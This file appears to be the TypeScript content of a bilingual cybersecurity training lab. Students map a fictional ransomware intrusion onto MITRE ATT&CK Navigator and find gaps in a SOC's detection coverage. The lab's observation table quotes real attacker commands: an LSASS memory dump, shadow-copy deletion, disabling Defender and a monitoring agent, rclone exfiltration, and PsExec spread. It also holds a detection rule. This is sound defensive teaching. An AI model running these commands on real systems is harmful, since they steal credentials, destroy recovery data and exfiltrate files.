import type { Block, L10n } from '../types';

// Online version of P1-1-LAB_ATTACK_Navigator_Threat_Informed_Defense_20261125.01.
// Short version (about 40 min, first contact with Navigator), 2026-12-07. Scenario and observations from the handout. The answer key (P1-1-KEY) is not part of the app.
const b = (en: string, fr: string): L10n => ({ en, fr });

const obs: [string, string, string, string, string][] = [
  ['1', 'D1 02:14', 'vpn-gw01', 'Attacker sends a crafted HTTP request to the internet-facing SSL-VPN portal and gets a shell on the appliance (unpatched vulnerability).', 'L’attaquant envoie une requête HTTP forgée au portail SSL-VPN exposé sur internet et obtient un shell sur l’équipement (vulnérabilité non corrigée).'],
  ['2', 'D1 02:31', 'owa-web01', 'A file `errorPage.aspx` is written in the IIS web root of the Outlook Web Access server; it accepts commands in a POST parameter.', 'Un fichier `errorPage.aspx` est écrit à la racine web IIS du serveur Outlook Web Access ; il accepte des commandes dans un paramètre POST.'],
  ['3', 'D1 02:40', 'owa-web01', '`w3wp.exe` launches `powershell.exe -nop -w hidden -enc JABjAD0A...` (Base64-encoded command).', '`w3wp.exe` lance `powershell.exe -nop -w hidden -enc JABjAD0A...` (commande encodée en Base64).'],
  ['4', 'D1 02:44', 'owa-web01', 'Beacon to `hxxps://cdn-sync[.]live` every 60 s using normal HTTPS POST requests.', 'Beacon vers `hxxps://cdn-sync[.]live` toutes les 60 s avec des requêtes HTTPS POST ordinaires.'],
  ['5', 'D1 02:52', 'owa-web01', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`', '`schtasks /create /tn "GoogleUpdateTaskMachineCore" /tr C:\\ProgramData\\gup.exe /sc onlogon /ru SYSTEM`'],
  ['6', 'D1 03:05', 'owa-web01', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).', '`rundll32.exe C:\\Windows\\System32\\comsvcs.dll MiniDump 624 C:\\Temp\\o.dmp full` (PID 624 = lsass.exe).'],
  ['7', 'D1 03:20', 'owa-web01', '`net group "Domain Admins" /domain` and `net user svc_backup /domain`', '`net group "Domain Admins" /domain` et `net user svc_backup /domain`'],
  ['8', 'D1 03:26', 'owa-web01', '`AdFind.exe -f objectcategory=computer > pcs.txt`, followed by a ping sweep of 10.1.0.0/16.', '`AdFind.exe -f objectcategory=computer > pcs.txt`, suivi d’un balayage ping de 10.1.0.0/16.'],
  ['9', 'D1 03:41', 'dc01', 'Interactive logon to the domain controller with the `svc_backup` account (a Domain Admin) from owa-web01.', 'Ouverture de session interactive sur le contrôleur de domaine avec le compte `svc_backup` (un Domain Admin) depuis owa-web01.'],
  ['10', 'D1 03:55', 'fs01', '`mstsc.exe` session from owa-web01 to the file server fs01 using `svc_backup`.', 'Session `mstsc.exe` depuis owa-web01 vers le serveur de fichiers fs01 avec `svc_backup`.'],
  ['11', 'D2 01:10', '35 servers', 'PsExec copies `gup.exe` to `\\\\<host>\\ADMIN$` and starts it as a service on 35 servers.', 'PsExec copie `gup.exe` vers `\\\\<host>\\ADMIN$` et le démarre comme service sur 35 serveurs.'],
  ['12', 'D2 01:22', '35 servers', '`Set-MpPreference -DisableRealtimeMonitoring $true`; `net stop wazuh-agent`', '`Set-MpPreference -DisableRealtimeMonitoring $true` ; `net stop wazuh-agent`'],
  ['13', 'D2 01:40', 'fs01', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 GB)', '`7z.exe a -pS3cr3t hr_fin.7z D:\\HR D:\\Finance` (42 Go)'],
  ['14', 'D2 02:05', 'fs01', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (upload to MEGA cloud storage).', '`rclone.exe copy hr_fin.7z mega:backup --transfers 8` (envoi vers le stockage cloud MEGA).'],
  ['15', 'D2 04:30', '35 servers', '`vssadmin delete shadows /all /quiet` and `bcdedit /set {default} recoveryenabled No`', '`vssadmin delete shadows /all /quiet` et `bcdedit /set {default} recoveryenabled No`'],
  ['16', 'D2 04:32', '35 servers', 'Files renamed `*.oasis` and ransom note `README_OASIS.txt` dropped; ESXi VMs encrypted.', 'Fichiers renommés en `*.oasis` et note de rançon `README_OASIS.txt` déposée ; VM ESXi chiffrées.'],
];

// The 8 observations used in class (numbers kept from the full report).
const SHORT = ['1', '2', '3', '6', '11', '13', '14', '16'];

export const p11Content: Block[] = [
  { type: 'h2', id: 'overview', text: b('In 40 minutes', 'En 40 minutes') },
  { type: 'p', text: b(
    'This is your first time with ATT&CK Navigator, the free MITRE tool that shows the ATT&CK matrix in your browser. You will read a short attack report, mark the attacker’s techniques on the matrix, then compare them with what your SOC can detect. At the end you will see, in red, where the SOC was blind.',
    'C’est votre première prise en main d’ATT&CK Navigator, l’outil gratuit de MITRE qui affiche la matrice ATT&CK dans le navigateur. Vous lisez un court rapport d’attaque, vous marquez les techniques de l’attaquant sur la matrice, puis vous les comparez avec ce que votre SOC sait détecter. À la fin, vous voyez en rouge où le SOC était aveugle.') },
  { type: 'table', head: [b('Part', 'Partie'), b('What you do', 'Ce que vous faites'), b('Time', 'Durée')], rows: [
    ['A', b('First steps in Navigator', 'Premiers pas dans Navigator'), '8 min'],
    ['B', b('Mark the attacker’s 8 techniques', 'Marquer les 8 techniques de l’attaquant'), '15 min'],
    ['C', b('Compare with the SOC and find the blind spots', 'Comparer avec le SOC et trouver les angles morts'), '12 min'],
    ['D', b('Two wrap-up questions', 'Deux questions de synthèse'), '5 min'],
  ] },
  { type: 'callout', tone: 'tip', title: b('What you need', 'Ce qu’il vous faut'), text: b(
    'A browser (Chrome, Edge or Firefox) and the file `AAL_SOC_coverage_layer.json` from the files of this activity, at the top of the page. Work in teams of 2 or 3. No virtual machine and no account are needed.',
    'Un navigateur (Chrome, Edge ou Firefox) et le fichier `AAL_SOC_coverage_layer.json` dans les fichiers de cette activité, en haut de la page. Travaillez en équipes de 2 ou 3. Aucune machine virtuelle ni aucun compte n’est nécessaire.') },

  { type: 'h2', id: 'scenario', text: b('The story', 'L’histoire') },
  { type: 'p', text: b(
    'You are a SOC analyst at Atlas Agro Logistics (AAL), a fictional Moroccan logistics company. The national CERT shared report CTI-2026-117 about the ransomware group GRAY OASIS, which hit a company like yours through its SSL-VPN. AAL uses the same VPN. Your CISO asks: “If GRAY OASIS attacked us tomorrow, where would we see it, and where would we be blind?”',
    'Vous êtes analyste SOC chez Atlas Agro Logistics (AAL), une entreprise logistique marocaine fictive. Le CERT national a partagé le rapport CTI-2026-117 sur le groupe ransomware GRAY OASIS, qui a frappé une entreprise comme la vôtre via son SSL-VPN. AAL utilise le même VPN. Votre RSSI demande : « Si GRAY OASIS nous attaquait demain, où le verrions-nous, et où serions-nous aveugles ? »') },
  { type: 'h3', text: b('What the attacker did (8 key observations)', 'Ce que l’attaquant a fait (8 observations clés)') },
  { type: 'p', text: b('From the first access on Day 1 at 02:14 to encryption on Day 2 at 04:32: 27 hours.', 'Du premier accès le jour 1 à 02:14 au chiffrement le jour 2 à 04:32 : 27 heures.') },
  { type: 'table', head: [b('#', '#'), b('Time', 'Heure'), b('Host', 'Hôte'), b('Observation', 'Observation')],
    rows: obs.filter(([n]) => SHORT.includes(n)).map(([n, time, host, en, fr]) => [n, time, host === '35 servers' ? b('35 servers', '35 serveurs') : host, b(en, fr)]) },
  { type: 'callout', tone: 'instructor', title: b('Fictional scenario', 'Scénario fictif'), text: b(
    'GRAY OASIS, AAL and CTI-2026-117 are invented for training. The behaviours come from public ransomware reports and match real ATT&CK techniques.',
    'GRAY OASIS, AAL et CTI-2026-117 sont inventés pour la formation. Les comportements viennent de rapports publics sur des ransomwares et correspondent à de vraies techniques ATT&CK.') },

  { type: 'h2', id: 'task-a', text: b('A · First steps in Navigator (8 min)', 'A · Premiers pas dans Navigator (8 min)') },
  { type: 'step', n: 'A1', title: b('Open Navigator and create a layer', 'Ouvrir Navigator et créer une couche'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Open https://mitre-attack.github.io/attack-navigator/', 'Ouvrez https://mitre-attack.github.io/attack-navigator/'),
      b('Click **Create New Layer**, then **Enterprise**. The matrix appears: each column is a **tactic** (the attacker’s goal), each cell is a **technique** (how they do it).', 'Cliquez sur **Create New Layer**, puis **Enterprise**. La matrice s’affiche : chaque colonne est une **tactique** (le but de l’attaquant), chaque case une **technique** (comment il s’y prend).'),
    ] },
    { type: 'callout', tone: 'tip', title: b('A layer is like a transparent sheet', 'Une couche est comme un calque'), text: b('You color techniques on it, save it as a file, and can stack it on another layer to compare.', 'Vous y colorez des techniques, vous l’enregistrez dans un fichier, et vous pouvez la superposer à une autre couche pour comparer.') },
  ] },
  { type: 'step', n: 'A2', title: b('Find, score and comment one technique', 'Trouver, noter et commenter une technique'), blocks: [
    { type: 'p', text: b('You will repeat these five clicks for every technique in part B, so take your time here.', 'Vous répéterez ces cinq clics pour chaque technique de la partie B : prenez votre temps ici.') },
    { type: 'list', ordered: true, items: [
      b('**Search:** click the magnifier icon (search & multiselect) in the top toolbar and type `T1003.001`.', '**Rechercher :** cliquez sur l’icône loupe (search & multiselect) dans la barre du haut et tapez `T1003.001`.'),
      b('**Select:** on the line **LSASS Memory**, click the **select** button, then close the search panel. The cell now has a blue outline. Clicking the name alone does nothing.', '**Sélectionner :** sur la ligne **LSASS Memory**, cliquez sur le bouton **select**, puis fermez le panneau de recherche. La case a maintenant un contour bleu. Cliquer sur le nom seul ne fait rien.'),
      b('**Score:** click the **123** icon (scoring) in the toolbar, type `1` and press Enter. The cell gets a color.', '**Noter :** cliquez sur l’icône **123** (scoring) dans la barre, tapez `1` et appuyez sur Entrée. La case prend une couleur.'),
      b('**Comment:** click the speech-bubble icon (comment) and type `Obs 6 - LSASS dump`.', '**Commenter :** cliquez sur l’icône bulle (comment) et tapez `Obs 6 - LSASS dump`.'),
      b('**Deselect:** click **deselect** (or the select icon → deselect all) before the next technique. Otherwise the next score also goes on this one.', '**Désélectionner :** cliquez sur **deselect** (ou l’icône de sélection → deselect all) avant la technique suivante. Sinon le prochain score s’applique aussi à celle-ci.'),
    ] },
    { type: 'callout', tone: 'checkpoint', title: b('Check', 'Vérification'), text: b('LSASS Memory is a **sub-technique** of OS Credential Dumping (T1003), in the Credential Access column. If you do not see it, click the small grip on the right of OS Credential Dumping to expand it. Hover the cell: your comment shows.', 'LSASS Memory est une **sous-technique** de OS Credential Dumping (T1003), dans la colonne Credential Access. Si vous ne la voyez pas, cliquez sur la petite poignée à droite de OS Credential Dumping pour la déplier. Survolez la case : votre commentaire s’affiche.') },
    { type: 'question', q: { id: 'p11s-a1', kind: 'short', prompt: b('A-1 · How many tactics (columns) does the Enterprise matrix show?', 'A-1 · Combien de tactiques (colonnes) la matrice Enterprise affiche-t-elle ?') } },
  ] },

  { type: 'h2', id: 'task-b', text: b('B · Mark the attacker’s techniques (15 min)', 'B · Marquer les techniques de l’attaquant (15 min)') },
  { type: 'step', n: 'B1', title: b('Match each observation to a technique', 'Associer chaque observation à une technique'), blocks: [
    { type: 'p', text: b('For each observation, ask: what is the attacker trying to do here? Pick the matching technique from the list below. Each one is used once. Observation 1 is done for you.', 'Pour chaque observation, demandez-vous : qu’essaie de faire l’attaquant ici ? Choisissez la technique correspondante dans la liste ci-dessous. Chacune sert une seule fois. L’observation 1 est faite pour vous.') },
    { type: 'table', head: [b('Technique (tactic)', 'Technique (tactique)'), b('In plain words, and the clue to look for', 'En clair, et l’indice à chercher')], rows: [
      ['T1003.001 LSASS Memory (Credential Access)', b('Steals passwords from the memory of the Windows process that holds them. **Clue:** `lsass`', 'Vole les mots de passe dans la mémoire du processus Windows qui les garde. **Indice :** `lsass`')],
      ['T1021.002 SMB/Windows Admin Shares (Lateral Movement)', b('Spreads to other computers through the hidden Windows admin share. **Clue:** `ADMIN$`, many servers', 'Se propage vers d’autres ordinateurs via le partage d’administration caché de Windows. **Indice :** `ADMIN$`, plusieurs serveurs')],
      ['T1059.001 PowerShell (Execution)', b('Runs commands with PowerShell, often hidden or encoded. **Clue:** `powershell.exe`', 'Exécute des commandes avec PowerShell, souvent cachées ou encodées. **Indice :** `powershell.exe`')],
      ['T1486 Data Encrypted for Impact (Impact)', b('Makes files unreadable to demand a ransom. **Clue:** ransom note, renamed files', 'Rend les fichiers illisibles pour exiger une rançon. **Indice :** note de rançon, fichiers renommés')],
      ['T1505.003 Web Shell (Persistence)', b('Hides a small web page on a server that obeys the attacker’s commands. **Clue:** a new `.aspx` file in the web root', 'Cache une petite page web sur un serveur, qui obéit aux commandes de l’attaquant. **Indice :** un nouveau fichier `.aspx` dans la racine web')],
      ['T1560.001 Archive via Utility (Collection)', b('Packs the stolen files into one compressed, password-protected archive. **Clue:** `7z.exe`, a password', 'Regroupe les fichiers volés dans une archive compressée protégée par mot de passe. **Indice :** `7z.exe`, un mot de passe')],
      ['T1567.002 Exfiltration to Cloud Storage (Exfiltration)', b('Sends the stolen data out to an online storage service. **Clue:** upload to MEGA', 'Envoie les données volées vers un service de stockage en ligne. **Indice :** envoi vers MEGA')],
    ] },
    { type: 'callout', tone: 'tip', title: b('How to match in 3 steps', 'Associer en 3 étapes'), text: b('1. Read the observation and spot the clue (a program name, a file, a place). 2. Find that clue in the right-hand column. 3. Check that the plain-words meaning fits what the attacker is doing at that moment.', '1. Lisez l’observation et repérez l’indice (un nom de programme, un fichier, un lieu). 2. Retrouvez cet indice dans la colonne de droite. 3. Vérifiez que le sens « en clair » correspond à ce que fait l’attaquant à ce moment.') },
    { type: 'callout', tone: 'checkpoint', title: b('Example: observation 1', 'Exemple : observation 1'), text: b('A crafted request to the internet-facing VPN gives a shell → **T1190 Exploit Public-Facing Application** (Initial Access).', 'Une requête forgée vers le VPN exposé sur internet donne un shell → **T1190 Exploit Public-Facing Application** (Initial Access).') },
    { type: 'question', q: { id: 'p11s-b1', kind: 'table', prompt: b('Your matches', 'Vos associations'),
      columns: [b('Observation', 'Observation'), b('Technique ID and name', 'ID et nom de la technique')],
      rows: 7, rowLabels: ['2', '3', '6', '11', '13', '14', '16'] } },
    { type: 'callout', tone: 'tip', title: b('Tip', 'Astuce'), text: b('Map the behaviour, not the tool. 7-Zip and rclone are tools; what matters is what they are used for here.', 'Rattachez le comportement, pas l’outil. 7-Zip et rclone sont des outils ; ce qui compte, c’est leur usage ici.') },
  ] },
  { type: 'step', n: 'B2', title: b('Mark them in Navigator', 'Les marquer dans Navigator'), blocks: [
    { type: 'list', ordered: true, items: [
      b('For T1190 and each technique of your table: search → select → score `1` → comment `Obs N` → deselect, as in A2. LSASS Memory is already done.', 'Pour T1190 et chaque technique de votre tableau : rechercher → sélectionner → score `1` → commentaire `Obs N` → désélectionner, comme en A2. LSASS Memory est déjà faite.'),
      b('Check: you should have **8 colored cells**.', 'Vérifiez : vous devez avoir **8 cases colorées**.'),
      b('Save: click the download icon (**download layer as json**) and keep the file `TEAMx_attack_layer.json`. Navigator keeps nothing when you close the tab.', 'Enregistrez : cliquez sur l’icône de téléchargement (**download layer as json**) et gardez le fichier `TEAMx_attack_layer.json`. Navigator ne garde rien quand vous fermez l’onglet.'),
    ] },
  ] },

  { type: 'h2', id: 'task-c', text: b('C · Find the SOC’s blind spots (12 min)', 'C · Trouver les angles morts du SOC (12 min)') },
  { type: 'step', n: 'C1', title: b('Open the SOC coverage layer', 'Ouvrir la couche de couverture du SOC'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Click the **+** tab, then **Open Existing Layer → Upload from local**, and choose `AAL_SOC_coverage_layer.json`.', 'Cliquez sur l’onglet **+**, puis **Open Existing Layer → Upload from local**, et choisissez `AAL_SOC_coverage_layer.json`.'),
      b('Hover a few colored cells to read why the SOC gave that score.', 'Survolez quelques cases colorées pour lire pourquoi le SOC a donné ce score.'),
    ] },
    { type: 'table', head: [b('Score', 'Score'), b('Meaning', 'Signification')], rows: [
      ['0', b('Not even logged: the SOC is blind', 'Même pas journalisé : le SOC est aveugle')],
      ['1', b('Logged, but no detection rule', 'Journalisé, mais aucune règle de détection')],
      ['2', b('A rule exists, never tested', 'Une règle existe, jamais testée')],
      ['3', b('Rule tested: the SOC would alert', 'Règle testée : le SOC alerterait')],
    ] },
  ] },
  { type: 'step', n: 'C2', title: b('Combine the two layers', 'Combiner les deux couches'), blocks: [
    { type: 'list', ordered: true, items: [
      b('Click the **+** tab, then **Create Layer from Other Layers**, domain **Enterprise**.', 'Cliquez sur l’onglet **+**, puis **Create Layer from Other Layers**, domaine **Enterprise**.'),
      b('Look at the letters: your attack layer is **a** and the coverage layer is **b** (if not, swap them in the formula).', 'Regardez les lettres : votre couche d’attaque est **a** et la couche de couverture est **b** (sinon, inversez-les dans la formule).'),
      b('In **score expression**, type the formula below and click **Create Layer**.', 'Dans **score expression**, tapez la formule ci-dessous et cliquez sur **Create Layer**.'),
      b('In the new layer: **layer controls → color setup**, set low value `0` = white and high value `3` = red.', 'Dans la nouvelle couche : **layer controls → color setup**, réglez la valeur basse `0` = blanc et la valeur haute `3` = rouge.'),
    ] },
    { type: 'code', lang: 'text', title: 'Score expression', code: 'a * (3 - b)' },
    { type: 'callout', tone: 'tip', title: b('What the formula does', 'Ce que fait la formule'), text: b('Only the attacker’s techniques count (a = 1). The less the SOC sees them, the higher the score: 3 = used by the attacker and invisible to the SOC.', 'Seules les techniques de l’attaquant comptent (a = 1). Moins le SOC les voit, plus le score est haut : 3 = utilisée par l’attaquant et invisible pour le SOC.') },
    { type: 'question', q: { id: 'p11s-c1', kind: 'long', prompt: b('C-1 · Which techniques are dark red (score 3)? At what stage of the attack are they: the beginning, the middle or the end?', 'C-1 · Quelles techniques sont rouge foncé (score 3) ? À quel moment de l’attaque se situent-elles : au début, au milieu ou à la fin ?') } },
    { type: 'question', q: { id: 'p11s-c2', kind: 'long', prompt: b('C-2 · The SOC detects T1486 (encryption) perfectly. Why is that of little comfort?', 'C-2 · Le SOC détecte parfaitement T1486 (le chiffrement). Pourquoi est-ce peu rassurant ?') } },
  ] },

  { type: 'h2', id: 'task-d', text: b('D · Wrap-up (5 min)', 'D · Synthèse (5 min)') },
  { type: 'question', q: { id: 'p11s-d1', kind: 'long', prompt: b('D-1 · Which blind spot would you fix first, and why?', 'D-1 · Quel angle mort corrigeriez-vous en premier, et pourquoi ?') } },
  { type: 'question', q: { id: 'p11s-d2', kind: 'long', prompt: b('D-2 · Answer the CISO in one sentence: would AAL see GRAY OASIS, and when?', 'D-2 · Répondez au RSSI en une phrase : AAL verrait-elle GRAY OASIS, et quand ?') } },
  { type: 'question', q: { id: 'p11s-ev', kind: 'evidence', prompt: b('Deliverables: your attack layer (.json) and a screenshot of your gap layer.', 'Livrables : votre couche d’attaque (.json) et une capture d’écran de votre couche des lacunes.') } },
  { type: 'callout', tone: 'checkpoint', title: b('Key idea to remember', 'Idée clé à retenir'), text: b('ATT&CK turns an attack report into a map. Laying your detection coverage on that map shows exactly where to invest first: the early steps of the attack, where there is still time to stop it.', 'ATT&CK transforme un rapport d’attaque en carte. Superposer votre couverture de détection sur cette carte montre exactement où investir en premier : les premières étapes de l’attaque, quand il est encore temps de l’arrêter.') },

  { type: 'h2', id: 'further', text: b('Going further (optional, after class)', 'Pour aller plus loin (optionnel, après le cours)') },
  { type: 'p', text: b('The full report has 16 observations. Map the other 8 below, add them to your attack layer, then build the gap layer again.', 'Le rapport complet compte 16 observations. Rattachez les 8 autres ci-dessous, ajoutez-les à votre couche d’attaque, puis reconstruisez la couche des lacunes.') },
  { type: 'img', src: 'img/p1-1-timeline.jpg', alt: b('Timeline of the 16 observations over two nights, from the VPN exploit at D1 02:14 to encryption at D2 04:32.', 'Chronologie des 16 observations sur deux nuits, de l’exploitation du VPN à J1 02:14 au chiffrement à J2 04:32.'), caption: b('The full intrusion timeline', 'La chronologie complète de l’intrusion') },
  { type: 'table', head: [b('#', '#'), b('Time', 'Heure'), b('Host', 'Hôte'), b('Observation', 'Observation')],
    rows: obs.filter(([n]) => !SHORT.includes(n)).map(([n, time, host, en, fr]) => [n, time, host === '35 servers' ? b('35 servers', '35 serveurs') : host, b(en, fr)]) },
  { type: 'list', items: [
    b('**Gap report:** write one page for the CISO: bottom line in 2 sentences, your gap layer image, the 5 gaps you would close first (why, telemetry needed, detection idea, effort), quick wins this month vs projects this quarter.', '**Rapport des lacunes :** rédigez une page pour le RSSI : conclusion en 2 phrases, l’image de votre couche des lacunes, les 5 lacunes à combler en premier (pourquoi, télémétrie nécessaire, idée de détection, effort), gains rapides ce mois-ci vs projets ce trimestre.'),
    b('**ATT&CK v20:** the old Defense Evasion tactic is now split into Stealth and Defense Impairment. For example, Disable or Modify Tools is now T1685; its old ID T1562.001 is revoked.', '**ATT&CK v20 :** l’ancienne tactique Defense Evasion est désormais séparée en Stealth et Defense Impairment. Par exemple, Disable or Modify Tools est maintenant T1685 ; son ancien ID T1562.001 est révoqué.'),
    b('**Compare with a real group:** open the ATT&CK page of a real group with similar methods and compare it with GRAY OASIS using a third layer (expression `a + c`).', '**Comparer avec un vrai groupe :** ouvrez la page ATT&CK d’un vrai groupe aux méthodes proches et comparez-le avec GRAY OASIS grâce à une troisième couche (expression `a + c`).'),
  ] },
  { type: 'question', q: { id: 'p11s-f1', kind: 'table', prompt: b('Optional: the other 8 observations', 'Optionnel : les 8 autres observations'),
    columns: [b('Observation', 'Observation'), b('Tactic', 'Tactique'), b('Technique ID and name', 'ID et nom de la technique')],
    rows: 8, rowLabels: ['4', '5', '7', '8', '9', '10', '12', '15'] } },
  { type: 'h3', text: b('Example detection idea', 'Exemple d’idée de détection') },
  { type: 'p', text: b('This simplified Sigma-style rule detects a process opening LSASS memory with read rights, the core of observation 6. It needs Sysmon Event ID 10 on servers, which AAL does not collect yet.', 'Cette règle simplifiée de style Sigma détecte un processus qui ouvre la mémoire de LSASS avec des droits de lecture, le cœur de l’observation 6. Elle nécessite l’Event ID 10 de Sysmon sur les serveurs, qu’AAL ne collecte pas encore.') },
  { type: 'code', lang: 'yaml', title: 'Sigma (simplified)', code: `title: LSASS memory access by unusual process
logsource: { product: windows, service: sysmon }
detection:
  sel:
    EventID: 10
    TargetImage|endswith: '\\lsass.exe'
    GrantedAccess|contains: ['0x1010', '0x1410', '0x1fffff']
  filter_legit:
    SourceImage|endswith: ['\\MsMpEng.exe', '\\wazuh-agent.exe']
  condition: sel and not filter_legit
level: high
tags: [attack.credential-access, attack.t1003.001]` },
  { type: 'h3', text: b('References', 'Références') },
  { type: 'list', items: [
    b('MITRE ATT&CK Enterprise v20: https://attack.mitre.org', 'MITRE ATT&CK Enterprise v20 : https://attack.mitre.org'),
    b('ATT&CK Navigator user guide: https://github.com/mitre-attack/attack-navigator', 'Guide d’utilisation d’ATT&CK Navigator : https://github.com/mitre-attack/attack-navigator'),
    b('MITRE Center for Threat-Informed Defense: https://ctid.mitre.org', 'MITRE Center for Threat-Informed Defense : https://ctid.mitre.org'),
    b('CISA, “Best Practices for MITRE ATT&CK Mapping” (2023)', 'CISA, « Best Practices for MITRE ATT&CK Mapping » (2023)'),
  ] },
];
